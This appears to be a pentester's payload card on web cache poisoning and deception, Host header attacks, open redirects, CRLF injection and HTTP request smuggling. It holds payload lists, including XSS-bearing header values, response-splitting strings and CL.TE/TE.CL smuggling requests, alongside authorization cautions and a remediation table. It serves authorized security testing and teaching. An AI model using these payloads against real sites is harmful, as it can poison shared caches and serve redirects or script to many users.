# Payload Card — Headers, Cache Poisoning/Deception, and Request Smuggling

> **Use with:** [vulns/17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md) · [vulns/16-request-smuggling.md](../vulns/16-request-smuggling.md) · [vulns/18-host-header-open-redirect-crlf.md](../vulns/18-host-header-open-redirect-crlf.md) · [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md) · **Safety:** Cache poisoning and request smuggling affect **all users** and shared connections. Test only in labs/staging or with explicit authorization; use cache-buster keys and harmless markers; never leave poisoned entries, never target real users, stop immediately on unexpected impact and report to the owner.

---

## 0. Quick workflow

```text
1. Map cache/CDN/proxy: headers (X-Cache, CF-Cache-Status, Age, Via, Server, X-Served-By), cacheable routes, 
   cache rules (static vs HTML vs API), Vary, cache key behavior (?params, headers, cookies, method)
2. Unkeyed input discovery: Param Miner, manual header reflection tests (X-Forwarded-Host, X-Forwarded-Scheme, 
   X-Host, X-Original-URL, X-Rewrite-URL, X-Forwarded-Prefix, X-Forwarded-For, custom analytics/debug headers)
3. Cache poisoning: find unkeyed input reflected in cacheable response (headers/body/redirect/JS) → poison with 
   unique cache-buster and harmless marker → verify MISS→HIT and fresh client gets marker → demonstrate impact 
   (redirect/XSS) with owner coordination; never poison real URL with harmful payload
4. Cache deception: append static-looking extension/path to authenticated page, check if cache stores private 
   content for other users (test with own account; don't access other users' cached data)
5. Request smuggling: identify HTTP/1.1 front-end + back-end; test CL.TE/TE.CL/TE.TE/H2 variants with 
   Burp HTTP Request Smuggler in lab/staging first; timing/differential probes; never poison live caches/users
6. Host header attacks: reset-link poisoning, cache poisoning via Host, routing/SSRF via Host, absolute-form
7. CRLF injection: marker headers in reflected header inputs; response splitting/Set-Cookie/Location only in labs
8. Stop at minimal proof; redacted evidence; report root cause + edge/origin fixes
```

---

## 1. Cache poisoning — unkeyed inputs

### 1.1 Unkeyed header probes

```http
X-Forwarded-Host: $COLLAB
X-Forwarded-Scheme: http
X-Forwarded-Proto: http
X-Forwarded-Ssl: off
X-Forwarded-Port: 80
X-Forwarded-Prefix: /evil
X-Forwarded-For: 127.0.0.1
X-Host: $COLLAB
X-Rewrite-URL: /admin
X-Original-URL: /admin
X-Original-Host: $COLLAB
X-HTTP-Host-Override: $COLLAB
X-Forwarded-Server: $COLLAB
Forwarded: host=$COLLAB;proto=http
X-Forwarded-Context: /evil
X-Forwarded-Path: /evil
X-Backend-Server: $COLLAB
X-Wap-Profile: http://$COLLAB/wap.xml
X-Api-Version: 1
X-Debug: 1
X-User-Id: 1
X-Tenant: 1
X-Original-URL variants for routing/WAF bypass
```

Test **one header at a time** with a cache-buster query (`?cb=rand`) or in lab; check whether response body/headers/Location/JS config/canonical/`og:url` contain your value and whether cache stores it. Burp **Param Miner** automates unkeyed header/param discovery safely (use conservative settings, rate-limited, authorized scope only).

### 1.2 Unkeyed query parameters / request data

- Cache key normalization differences: parameters ignored by cache but used by app (`utm_*`, `fbclid`, `gclid`, `callback`, `_`), `?` vs `&`, encoded/duplicate params, path normalization (`/x` vs `/x/`, `//x`, `/x..;/`), method override, cookie values, body params on POST (cache may key on URL/path only for some CDN configs).
- Headers unkeyed in cache key but reflected by app or used in redirects/absolute URLs (Host, X-Forwarded-Host, X-Forwarded-Scheme).
- `Vary` missing (language via `Accept-Language`, cookie, `X-Forwarded-Host`), inconsistent `Vary`.

### 1.3 Poisoning probes (harmless markers)

Use a **unique cache-buster parameter/path** where possible so poisoning affects only your test key (recommended for any production testing):

```http
GET /?cb=7f3a123 HTTP/1.1
Host: $TARGET
X-Forwarded-Host: cachetest-7f3a.$COLLAB
```

```http
GET /?cb=7f3a123 HTTP/1.1
Host: $TARGET
X-Forwarded-Host: $TARGET
X-Forwarded-Scheme: http
```

Response might contain `http://$TARGET/...` or redirect to attacker; look for reflected values in HTML/JS/Location/canonical/`og:url`.

**Check caching:**

```text
First request: Cache-Control/Age/X-Cache: MISS (or no cache header)
Second request (same URL, no attacker header): X-Cache: HIT / Age increases; body contains marker
Fresh client/incognito/cookie-less request to same URL: receives marker (test only on a safe test key)
```

**Impact demonstration (only on test keys/authorized):**

- **XSS via unkeyed header/param reflected in HTML/JS:** e.g., `X-Forwarded-Host` in `<script src="//$HOST/app.js">` or canonical link; a header value like `"><script>alert(1)</script>` if unescaped (in labs/authorized). For production, use marker `cache-7f3a` (no harmful script) and report potential; coordinate before demonstrating script execution on a live URL.
- **Redirect poisoning:** app/edge redirects based on `X-Forwarded-Host`/`X-Forwarded-Proto` to attacker URL → cached 301/302 for `/` or `/login`.
- **Web cache deception (WCD):** authenticated user visits `/account` (private) with path `/account.css` or `/account/foo.js`/`/account%23.css`/`/account;.css`; if CDN caches it as static and serves to unauthenticated users → sensitive data cached. Test with your own account first; don't read others' cached data (you may accidentally see another user's; stop and report if so).
- **Do not** leave poisoned cache entries for production URLs; if using test key, allow TTL expiry/purge; if accidental pollution of real URL, immediately report to owner with details.

### 1.4 Cache poisoning payload formats (generic)

```text
# Host/X-Forwarded-Host in reflected absolute URL/JS config/canonical
X-Forwarded-Host: cache7f3a.$COLLAB
X-Forwarded-Host: $COLLAB"><script>/*marker*/</script>
X-Forwarded-Host: $ATTACKER
# X-Forwarded-Scheme/Proto → redirect to http (downgrade), mixed content, cache key confusion
X-Forwarded-Scheme: http
X-Forwarded-Proto: http
# X-Forwarded-Prefix / path traversal in HTML links
X-Forwarded-Prefix: /evil7f3a
# Method/override
X-HTTP-Method-Override: GET
# Parameter cloaking / normalization
?cb=1&utm_source=<marker>&x=legit
?cb=1&utm_source=x&utm_medium=<marker>
```

**Cache poisoning for stored XSS via an unkeyed parameter with cache key normalization:** some caches ignore specific query parameters (e.g., `utm_*` or parameters after a certain count) or normalize duplicate/encoded parameters while the origin still uses them. If an ignored parameter is reflected in a cacheable response, poisoning that URL affects every user requesting the same key. Example: `/app.js?utm_source=<marker>` cached under the canonical key `/app.js`, so all visitors receive the poisoned body. Use Param Miner to find ignored parameters, and confirm with a unique cache-buster that the response is stored under the shared key. Cache key confusion (path confusion, encoded separators, duplicate parameters) can widen the affected key space — test each CDN/origin combination in a lab.

---

## 2. Host header attack payloads

```text
Host: $COLLAB
Host: $TARGET@$COLLAB
Host: $COLLAB#$TARGET
Host: $COLLAB:$TARGET
Host: $COLLAB.
Host: $TARGET.$COLLAB
Host: $TARGET:$PORT
X-Forwarded-Host: $COLLAB
X-Forwarded-Host: $COLLAB, $TARGET
X-Forwarded-Host: $TARGET, $COLLAB
Forwarded: host=$COLLAB;proto=https
X-Forwarded-Proto: http
X-Forwarded-Port: 80
X-Forwarded-Server: $COLLAB
X-Forwarded-Prefix: /evil
X-Original-URL: https://$COLLAB/
X-Rewrite-URL: https://$COLLAB/
```

**Uses:** password reset link poisoning (trigger reset for your own account, inspect email link), email verification/invite links, cache poisoning of canonical/redirect/JS URLs, routing to internal vhosts (only in-scope hosts), bypassing access rules based on Host. Full methodology in [vulns/18-host-header-open-redirect-crlf.md](../vulns/18-host-header-open-redirect-crlf.md).

**Duplicate Host headers:** raw Burp request with two `Host:` lines; some proxies use first, origin uses last (or vice versa) → route to different backend/cache key confusion. HTTP/2 `:authority` vs `Host` header mismatch (some servers honor one, proxies another).

---

## 3. Open redirect payloads (header/cache/redirect interactions)

```text
https://$ATTACKER
//$ATTACKER
///$ATTACKER
////$ATTACKER
https://$TARGET@$ATTACKER
https://$TARGET%40$ATTACKER
https://$TARGET.$ATTACKER
https://$ATTACKER?$TARGET
https://$ATTACKER#$TARGET
https://$ATTACKER%23$TARGET
https://$TARGET%2f@$ATTACKER
https://$TARGET%5c@$ATTACKER
https://$TARGET\@$ATTACKER
/\$ATTACKER
\/$ATTACKER
/%5c$ATTACKER
/%2f%2f$ATTACKER
/%2f/$ATTACKER
//$ATTACKER/%2e%2e
http:%2f%2f$ATTACKER
https:/%2f$ATTACKER
javascript:alert(document.domain)
data:text/html,<script>alert(document.domain)</script>
```

Combine with `redirect_uri`/`next`/`return`/`url` params; see [vulns/18-host-header-open-redirect-crlf.md](../vulns/18-host-header-open-redirect-crlf.md) for validation bypass tables. Impact: OAuth code theft, SSRF filter bypass, phishing, cache poisoning of redirects.

---

## 4. CRLF injection payloads

```text
%0d%0aX-Injected:%20crlf7f3a
%0aX-Injected:%20crlf7f3a
%0d%0aSet-Cookie:%20crlf7f3a=1;%20Path=/
%0d%0aLocation:%20https://$ATTACKER
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
%250d%250aX-Injected:%20crlf7f3a
%0d%0aBcc:%20your-test@example.com
%0d%0aContent-Security-Policy:%20default-src%20*
```

- Where: redirect params (`Location`), language/cookie setters, `Content-Disposition` filenames, custom headers, email subject/from/to (contact/invite forms), logs.
- Test with safe marker headers (`X-Injected: crlf7f3a`) first; inspect raw response (Burp/curl `-D`), browsers/curl may normalize. Response splitting/cache poisoning only in labs/authorized with unique cache-buster; Set-Cookie/response splitting can affect shared caches/connections → coordinate.
- HTTP/2 CRLF in header values: older proxies may accept/normalize → splitting; H2→H1 downgrades; HTTP Request Smuggler tests this (labs).
- Email header injection: use your own mailbox only; don't spam.

---

## 5. HTTP request smuggling payloads

**Read [vulns/16-request-smuggling.md](../vulns/16-request-smuggling.md) first** for detailed byte framing, parser behavior, and detection cautions. Use **Burp HTTP Request Smuggler** extension in labs/staging first; production tests only with explicit authorization and minimal single-request timing probes.

### 5.1 CL.TE (front-end uses Content-Length, back-end uses Transfer-Encoding: chunked)

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

*(Illustrative framing: the front-end forwards all bytes based on CL; the back-end treats `0\r\n\r\n` as end of chunked body and the remaining bytes `SMUGGLED` as the start of the next request. Exact Content-Length must equal the byte length of the chunked body as counted by the front-end, including CRLFs — compute with a script/Burp extension, don't guess.)*

### 5.2 TE.CL (front-end uses Transfer-Encoding, back-end uses Content-Length)

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Host: $TARGET

0


```

*(Illustrative: front-end forwards chunked data; back-end reads only `Content-Length: 4` bytes (`5c\r\n`), leaving the rest as the next request. Exact numbers depend on front-end/back-end parser behavior — use HTTP Request Smuggler to compute reliably.)*

### 5.3 TE.TE obfuscations (both support TE; trick one to ignore it)

```http
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: identity
Transfer-Encoding: chunked
Transfer-encoding: x
Transfer-Encoding:[tab]chunked
Transfer-Encoding: chunked
X: X
```

(plus whitespace variants, duplicate headers, line folding, `Transfer-Encoding: chunked%0d%0a...`; header ordering variations).

### 5.4 H2.CL / H2.TE / H2 downgrade

```text
HTTP/2 request with content-length header injected/contradicting :method/:path/body
HTTP/2 headers with transfer-encoding: chunked
CRLF in HTTP/2 header value: foo: bar\r\nTransfer-Encoding: chunked (older proxies)
:method/:path smuggling (H2 pseudo-header confusion), H2→H1 conversion issues
```

Use Burp Repeater HTTP/2 with HTTP Request Smuggler extension; labs/staging first.

### 5.5 Detection approach (lab/safe)

```text
1. Use Burp HTTP Request Smuggler: "Scan" / "Smuggle probe" with conservative settings; 
   it detects desync via timing and differential responses.
2. Timing probes: send crafted request; a desync often causes a measurable delay/timeout on back-end 
   waiting for more data (CL.TE) vs immediate response. Use single request, no high concurrency.
3. Differential: compare normal request response vs smuggled request effect on next request on same connection:
   e.g., front-end blocks /admin (403) but smuggled next request gets origin /admin response (200 marker) in lab/authorized.
4. Never use "attack" modes that poison caches or target other users on production.
```

### 5.6 Smuggling → cache poisoning chain (see [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md))

Lab/staging only:

```text
1. Find cacheable target URL (e.g., /?cb=testkey or /static/x.js in staging)
2. Construct smuggled request that produces attacker-controlled response for the next/queued request
3. Send prefix to back-end connection so cache's next fetch (for the clean URL) gets attacker content
4. Verify X-Cache MISS→HIT contains harmless marker (never real XSS payload on shared/production caches)
5. Demonstrate with fresh client/incognito; report + coordinate purge if any real URL affected
```

Proof in labs: local Nginx + Gunicorn/Node with URL reflection; show cache HIT serving marker for `/`; explain real-world impact (mass XSS/redirect). On bug bounty: confirm parser desync via safe timing/differential or ACL bypass; only attempt cache poisoning demo on staging or with program approval using harmless marker + cleanup.

---

## 6. Evidence and safety

- **Cache poisoning:** request(s), cache headers (MISS/HIT), marker response, fresh-client verification, cache key analysis, note test key and cleanup/expiry, no real user impact, no harmful payload on shared cache.
- **Host header:** reset email/link evidence with `$COLLAB` host and valid token on own account (redact token), cache proof with marker, routing/differential proof for internal vhost (in-scope only).
- **CRLF:** raw response bytes showing injected marker header; no response splitting on production caches/users; lab for splitting/XSS.
- **Smuggling:** raw bytes (hex), HTTP Request Smuggler output/screenshots, timing/differential evidence, versions of front/back end, scope (lab/staging/production with permission), no caches/users harmed.
- **Do not** leave poisoned cache entries; if accidental, notify program owner immediately and help purge; rotate any exposed tokens.
- **Severity:** cache poisoning → mass XSS/redirect = Critical; smuggling ACL bypass to admin = High/Critical; smuggling primitive alone = Medium/High; host header reset poisoning = High/Critical; CRLF header injection with Set-Cookie/CSP/cache impact = High; plain open redirect = Low/Medium (High when chained with OAuth/SSRF).

---

## 7. Remediation quick reference

| Issue | Fix |
|---|---|
| Cache poisoning | Don't cache dynamic/authenticated/error/redirect responses; include all inputs in cache key or strip unkeyed inputs (`Vary` correct); normalize/validate forwarded headers at edge; strip client-supplied `X-Forwarded-*`/Host at edge or reject if untrusted; use `Cache-Control: private/no-store` for sensitive pages; cache only allowlisted static assets; monitor cache integrity/purge |
| Host header | Server-side canonical base URL for links/emails/redirects; strict host allowlist at edge+app; trust forwarded headers only from known proxies and overwrite client values; framework trusted hosts/proxy config; don't use Host for routing decisions; no cache of Host-reflected responses |
| Open redirect | Map keys to server-side URLs, or parse+validate exact origin/scheme, relative-path only with safe helpers; no `javascript:`/`data:`; OAuth redirect_uri exact match |
| CRLF | Never concatenate input into headers/email headers/logs; framework header APIs; reject CR/LF/control chars; modern servers keep patched; structured logging; encode email fields; `Context`/style sanitization; tests |
| Request smuggling | Strict RFC-compliant parsing at edge and origin; reject CL+TE, duplicate/obfuscated TE, invalid chunks; normalize/reject forbidden headers on H2→H1 conversion; avoid H2→H1 downgrade or use hardened proxies; end-to-end HTTP/2 where possible; don't expose origin directly; authorize at origin not only edge; CSD: don't respond before reading body or close connection on early responses; keep proxies/CDNs patched; monitor anomalies; cache integrity checks |
| CSD/client-side desync | Avoid early responses on keep-alive connections (close connection), correct H2 stream handling; research/mitigations from Kettle "Browser-Powered Desync Attacks" |

---

## 8. References

- [vulns/17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md), [vulns/16-request-smuggling.md](../vulns/16-request-smuggling.md), [vulns/18-host-header-open-redirect-crlf.md](../vulns/18-host-header-open-redirect-crlf.md), [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md)
- PortSwigger Web Security Academy — web cache poisoning labs, cache deception labs, HTTP request smuggling labs, host header labs, CRLF injection labs.
- PortSwigger Research — James Kettle: "Practical Web Cache Poisoning" (2018), "Web Cache Entanglement" (2020), "HTTP Desync Attacks" (2019), "HTTP/2: The Sequel is Always Worse" (2021), "Browser-Powered Desync Attacks" (2022), "The Tick" (2023); "Host header attacks" research.
- Burp extensions: **Param Miner**, **HTTP Request Smuggler**, **Turbo Intruder** (for timing experiments); RFC 9110/9112/9113; OWASP WSTG-CONF/ATHN; CWE-444, CWE-290 (auth bypass by spoofing), CWE-644 (improper neutralization of HTTP headers), CWE-113 (CRLF injection), CWE-601.
